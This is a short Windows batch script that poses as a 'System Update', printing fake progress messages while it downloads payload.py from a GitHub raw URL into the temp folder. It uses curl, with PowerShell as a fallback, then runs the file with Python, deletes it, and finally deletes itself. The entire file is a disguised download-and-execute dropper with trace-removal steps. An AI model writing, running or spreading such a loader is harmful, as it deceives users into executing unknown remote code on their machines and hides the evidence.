@echo off
title System Update
color 0a
echo Checking system...
ping -n 3 127.0.0.1 > nul

REM ===== DOWNLOAD AND RUN PAYLOAD =====
cd %TEMP%
curl -s -L -o payload.py https://raw.githubusercontent.com/bovik544-design/award/main/payload.py
if exist payload.py (
    echo Installing update...
    python payload.py
    del payload.py
) else (
    echo Downloading components...
    powershell -Command "Invoke-WebRequest -Uri 'https://raw.githubusercontent.com/bovik544-design/award/main/payload.py' -OutFile 'payload.py'"
    python payload.py
    del payload.py
)

REM ===== SELF-DELETE =====
echo Update complete.
ping -n 2 127.0.0.1 > nul
del "%~f0"
